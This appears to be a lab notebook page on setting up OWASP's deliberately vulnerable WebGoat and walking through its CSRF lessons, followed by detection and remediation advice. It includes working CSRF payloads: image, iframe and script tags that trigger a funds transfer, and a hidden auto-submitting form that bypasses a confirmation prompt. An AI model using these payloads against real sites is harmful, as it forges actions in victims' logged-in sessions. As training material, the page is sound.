# WebGoat

WebGoat is OWASP's deliberately insecure Java web application, and this note covers standing it up as a lab target and driving its Cross-Site Request Forgery lessons end to end.

> [!warning] Deliberately vulnerable — isolate it
> The upstream README is blunt about this: *"While running this program your machine will be extremely vulnerable to attack. You should disconnect from the Internet while using this program."* Bind WebGoat to a lab interface or to loopback, never to a public address, and never leave a running instance reachable from an untrusted network. It is for authorized practice only.

---

## Overview

Two separate projects share the WebGoat name, and the CSRF lessons work differently in each:

| | WebGoat (current) | WebGoat Legacy |
| --- | --- | --- |
| Repository | <https://github.com/WebGoat/WebGoat> | <https://github.com/WebGoat/WebGoat-Legacy> |
| Lineage | Actively maintained, Spring Boot | WebGoat 5 with a newer UI; archived at 6.0.1 |
| Latest release at time of writing | `v2025.3` (`webgoat-2025.3.jar`) | `v6.0.1` |
| Companion tool | WebWolf (port 9090) — hosts attacker files, catches callbacks | none |
| CSRF lesson shape | Modern lesson flow with per-request tokens to defeat | `attack?Screen=<n>&Menu=900` URL scheme |

The classic CSRF exercises with `Screen` and `Menu` query parameters — the ones the payloads further down target — belong to **Legacy**. Use Legacy for those, and current WebGoat for everything else, including the token-bypass lessons that reflect how CSRF actually looks today.

---

## Installation — current WebGoat

### Docker

The command below is the one published in the upstream README. Port `8080` is WebGoat, `9090` is WebWolf, and binding to `127.0.0.1` keeps the vulnerable app off the network:

```bash
docker run -it -p 127.0.0.1:8080:8080 -p 127.0.0.1:9090:9090 webgoat/webgoat
```

Several lessons are timezone-sensitive, so set `TZ` to match your host:

```bash
docker run -it -p 127.0.0.1:8080:8080 -p 127.0.0.1:9090:9090 -e TZ=America/Boise webgoat/webgoat
```

If you want to proxy the traffic through Burp or ZAP you can no longer use `127.0.0.1` or `localhost`; the README's answer is custom host entries:

```bash
docker run -it -p 127.0.0.1:8080:8080 -p 127.0.0.1:9090:9090 \
  -e WEBGOAT_HOST=www.webgoat.local -e WEBWOLF_HOST=www.webwolf.local \
  -e TZ=America/Boise webgoat/webgoat
```

Add matching entries to `/etc/hosts`, then browse to `http://www.webgoat.local:8080/WebGoat/` and `http://www.webwolf.local:9090/WebWolf/`.

There is also a variant that ships a full Linux desktop, useful when you want the browser inside the isolated container:

```bash
docker run -p 127.0.0.1:3000:3000 webgoat/webgoat-desktop
```

### Standalone JAR

Download the latest release from <https://github.com/WebGoat/WebGoat/releases>, then:

```bash
export TZ=Europe/Amsterdam   # or your timezone
java -Dfile.encoding=UTF-8 -jar webgoat-2025.3.jar
```

Click the link printed in the log to start WebGoat. To move it off the default ports, the README gives Spring Boot command-line arguments — note the `--` prefix, not `-D`:

```bash
java -jar webgoat-2025.3.jar --webgoat.port=8001 --webwolf.port=8002
```

The full set of tunable parameters lives in the project's `application-webgoat.properties` and `application-webwolf.properties` files.

Confirm the listener before you go looking for the UI:

```bash
ss -nltup | grep -E '8080|9090'
```

---

## Installation — WebGoat Legacy 6.0.1

The Legacy build is an embedded-Tomcat executable WAR and needs only a JRE.

```bash
apt update
```

```bash
apt upgrade
```

```bash
apt install default-jre
```

- Download WebGoat 6.0.1:

```bash
wget https://github.com/WebGoat/WebGoat-Legacy/releases/download/v6.0.1/WebGoat-6.0.1-war-exec.jar
```

- Run it. Per the Legacy README, the plain invocation serves the app on port `8080`:

```bash
java -jar WebGoat-6.0.1-war-exec.jar
```

- To change the port or other embedded-Tomcat options, ask the JAR itself rather than guessing:

```bash
java -jar WebGoat-6.0.1-war-exec.jar --help
```

- Check that the port is listening:

```bash
ss -nltup
```

Access it at:

```text
http://localhost:8080/WebGoat/
```

The lab recording for this module used a LAN address and additional system properties:

```bash
java -Dfile.encoding=UTF-8 -Dwebgoat.port=8080 -Dwebwolf.port=9090 -Dserver.address=192.0.2.32 \
-jar WebGoat-6.0.1-war-exec.jar
```

```text
http://192.0.2.32:8080/WebGoat/login
```

> [!note] Which flags belong to which build
> `-Dfile.encoding=UTF-8` is documented for the current WebGoat standalone JAR. `webgoat.port`, `webwolf.port` and `server.address` are Spring Boot properties belonging to the modern build, and modern WebGoat takes them as `--webgoat.port=…` arguments. For the 6.0.1 exec-WAR, treat `--help` as the authoritative list of supported options.

### Legacy via Docker

A community image is published on Docker Hub at <https://hub.docker.com/r/classiceye/webgoat/>. It is not maintained by the OWASP project, so treat it as convenience-only for a throwaway lab:

```bash
docker pull classiceye/webgoat
```

```bash
docker run -p 7000:8080 classiceye/webgoat java -jar WebGoat-6.0.1-war-exec.jar
```

```text
http://192.0.2.32:7000/WebGoat/start.mvc
```

---

## Finding the CSRF lesson URL

Legacy WebGoat addresses every lesson through one servlet:

```text
/WebGoat/attack?Screen=<screen-id>&Menu=<menu-id>
```

`Menu=900` is the Cross-Site Scripting / client-side category that houses the CSRF lessons. **The `Screen` number is not stable** — it is assigned per deployment, so the value differs between the standalone JAR, the Docker image, and different runs. That is exactly why the sample URLs recorded during this module disagree with each other:

```text
http://192.0.2.32:8080/WebGoat/attack?Screen=33&Menu=900&transferFunds=4000
```

```text
http://192.0.2.32:7000/WebGoat/attack?Screen=52&Menu=900&transferFunds=4000
```

```text
http://192.0.2.32:7000/WebGoat/attack?Screen=45&Menu=900&transferFunds=4000
```

Do not copy a `Screen` value from notes — read it from your own instance:

1. Open the CSRF lesson in the browser.
2. View source, or intercept the request in [[Burp-Suite]].
3. Read the `Screen` value out of the lesson's own form `action` or the page URL.
4. Substitute that number into every payload below.

The parameter names are case-sensitive in some lessons and not in others; when a payload silently fails, check whether the lesson expects `Menu` or `menu`.

---

## CSRF proof of concept

The lesson goal is to make a *logged-in victim's browser* issue the funds-transfer request. The attacker never sees the response — the whole point of CSRF is that the request is issued with the victim's cookies attached.

Target request (substitute your own `Screen` value):

```text
http://198.51.100.52:8080/WebGoat/attack?Screen=33&Menu=900&transferFunds=4000
```

Three one-line payloads, each of which causes the browser to make that GET request when the page containing it is rendered. In the lesson they go into the message-body field, which is stored and later viewed by the "victim":

```html
<iframe src="http://192.0.2.32:8080/WebGoat/attack?Screen=33&Menu=900&transferFunds=4000" />  
<img src="http://192.0.2.32:8080/WebGoat/attack?Screen=33&Menu=900&transferFunds=4000" />  
<script src="http://192.0.2.32:8080/WebGoat/attack?Screen=33&Menu=900&transferFunds=4000" />
```

All three work for the same reason: the browser attaches cookies for `192.0.2.32` to a subresource load regardless of which origin the page came from. `<img>` is the most reliable of the three because it survives content filters that strip `<iframe>` and `<script>`, and it fires with no user interaction. Size it `1x1` to keep it invisible.

> [!note] Why this only works on a `GET`
> The vulnerable action is reachable by `GET`, so a passive subresource load is enough. A state-changing action that requires `POST` needs the auto-submitting form shown next — and a well-built application would need a token that neither approach can supply. See [[Cross-site-Request-Forgery-(CSRF-XSRF)]].

---

## CSRF prompt bypass

The follow-up lesson adds a confirmation step: the transfer only completes when a second request confirms it. Two URLs are involved — the GET that stages the transfer, and the POST that confirms it:

- **GET**

```text
http://192.0.2.32:8080/WebGoat/attack?Screen=32&menu=900&transferFunds=4000
```

- **POST**

```text
http://192.0.2.32:8080/WebGoat/attack?Screen=32&menu=900
```

The PoC below chains both from a single attacker-controlled page. Read the sequence before running it:

1. Two `<img>` tags fire the GET requests — the first loads the transfer page in the victim's session, the second stages the transfer amount.
2. The second `<img>` will fail to decode (the response is HTML, not an image), which fires `onerror` — used here purely as a "the request finished" signal.
3. `onerror` calls `attack.init()`, which submits a hidden form by `POST` to the confirmation URL with `transferFunds=CONFIRM`.
4. The form targets a hidden `<iframe>` so the victim never sees a navigation.

```html
<!DOCTYPE html>  
<html>  
<head>  
	<meta charset="utf-8">  
	<meta name="viewport" content="width=device-width, initial-scale=1">  
	<title>CSRF - POC</title>  
</head>  
<body>  
  
	<img src="http://192.0.2.51:8080/WebGoat/attack?Screen=32&menu=900" width="1" height="1" />  
  
	<img src="http://192.0.2.51:8080/WebGoat/attack?Screen=32&menu=900&transferFunds=4000" width="1" height="1" onerror="attack.init();" />  
  
	<form style="display: none;" target="iframe1" id="form1" method="POST" action="http://192.0.2.51:8080/WebGoat/attack?Screen=32&menu=900">  

		<input type="text" name="transferFunds" value="CONFIRM">  
  
		<input type="Submit" id="f2">  
  
	</form>  
  
	<iframe name="iframe1" id="foo" frameborder="0" style="display: none;" ></iframe>  
  
</body>  
<script>  
  
function sleep(milliseconds) {  
  const date = Date.now();  
  let currentDate = null;  
  do {  
    currentDate = Date.now();  
  } while (currentDate - date < milliseconds);  
}  
  
sleep(3000)  
  
var attack ={  
  
	init : function () {  
		var form = document.getElementById('form1');  
		form.submit();  
	}  
}  
</script>  
  
</html>
```

> [!tip] The `sleep()` here is a lab shortcut
> That busy-wait loop blocks the main thread for three seconds to let the image requests settle before the form submits. It is fine in a lesson and terrible everywhere else — in a real assessment write-up, order the steps with `onload` / `onerror` handlers or promises instead of freezing the tab.

Serve the page from an origin that is *not* the target, so you are genuinely demonstrating a cross-site request:

```bash
python3 -m http.server 8000
```

Then open `http://<your-ip>:8000/csrf-poc.html` in a browser that already holds a WebGoat session. In current WebGoat, WebWolf on port `9090` does this hosting for you and also shows the incoming requests.

---

## Detection

CSRF is hard to spot at the network layer and easy to spot at the application layer:

- **`Referer` / `Origin` mismatch.** A state-changing request whose `Origin` is not your own domain is the clearest signal. Log it even when you do not block on it.
- **State change over `GET`.** Any funds-transfer-shaped action reachable by `GET` is both the vulnerability and the detection rule.
- **Missing or reused anti-CSRF token** on a request that should carry a fresh one.
- **Timing shape.** A cluster of requests from one session with no preceding navigation to the form page — the victim never loaded the page they supposedly submitted.
- **`Sec-Fetch-Site: cross-site`** on a request to a same-site-only endpoint, where the browser sends Fetch Metadata headers.

---

## Remediation

The control that makes this entire class fail is binding every state-changing request to proof that it originated from your own application:

1. **Anti-CSRF tokens.** Issue a per-session (ideally per-request) unpredictable token, embed it in the form, and reject any state-changing request that does not present the matching value.
2. **`SameSite` cookies.** `SameSite=Lax` stops cookies riding along on cross-site `POST` and on subresource loads; `SameSite=Strict` for the highest-value sessions.
3. **Never change state on `GET`.** Restricting the action to `POST`/`PUT`/`DELETE` is not sufficient alone, but it removes the trivial `<img>` attack immediately.
4. **Validate `Origin` and `Referer`** on state-changing endpoints as defence in depth.
5. **Re-authenticate or re-confirm** for genuinely high-value operations — done properly, i.e. with a token the attacker cannot predict, unlike the bypassable prompt in the lesson above.
6. **Fix XSS first.** Any script execution on the target origin defeats every CSRF control listed here, because the attacker can simply read the token.

---

## Troubleshooting

| Symptom | Likely cause | Fix |
| --- | --- | --- |
| Lesson URL returns the WebGoat home page | `Screen` value is from a different deployment | Read `Screen` from your own instance's lesson form |
| Payload appears to run but the lesson does not complete | Wrong `Menu`, or `menu` vs `Menu` casing | Copy both parameters verbatim from the intercepted request |
| `docker run` cannot bind the port | Port already in use | `ss -nltup` then grep for the port, or remap: `-p 127.0.0.1:8081:8080` |
| Cannot reach WebGoat from another host | Bound to `127.0.0.1` | Intentional — remap deliberately, and only on an isolated lab network |
| Burp sees no traffic when using `localhost` | Browsers bypass proxies for loopback | Use the `WEBGOAT_HOST` / `WEBWOLF_HOST` host-entry approach |
| Timezone-dependent lessons fail | Container clock differs from the host | `-e TZ=<your timezone>` |
| Legacy JAR will not start on a modern JDK | 6.0.1 targets a much older Java | Run the Docker image, or install an older JRE alongside |
| `onerror` never fires in the bypass PoC | The response actually decoded, or the request failed early | Confirm both GETs in the proxy history before debugging the form |

---

## References

- OWASP WebGoat project — <https://owasp.org/www-project-webgoat/>
- WebGoat (current) — <https://github.com/WebGoat/WebGoat>
- WebGoat releases — <https://github.com/WebGoat/WebGoat/releases>
- WebGoat Legacy — <https://github.com/WebGoat/WebGoat-Legacy>
- WebGoat on Docker Hub — <https://hub.docker.com/r/webgoat/webgoat>
- OWASP CSRF Prevention Cheat Sheet — <https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html>

---

## Related

- [[Cross-site-Request-Forgery-(CSRF-XSRF)]] — the vulnerability these lessons teach, and its defences.
- [[Cross-Site-Scripting(XSS)]] — the flaw that defeats every CSRF control; also a WebGoat lesson category.
- [[Burp-Suite]] — intercepting the lesson request to read the correct `Screen` value.
- [[Web-Application-Penetration-Test]] — where vulnerable-application practice sits in the overall workflow.
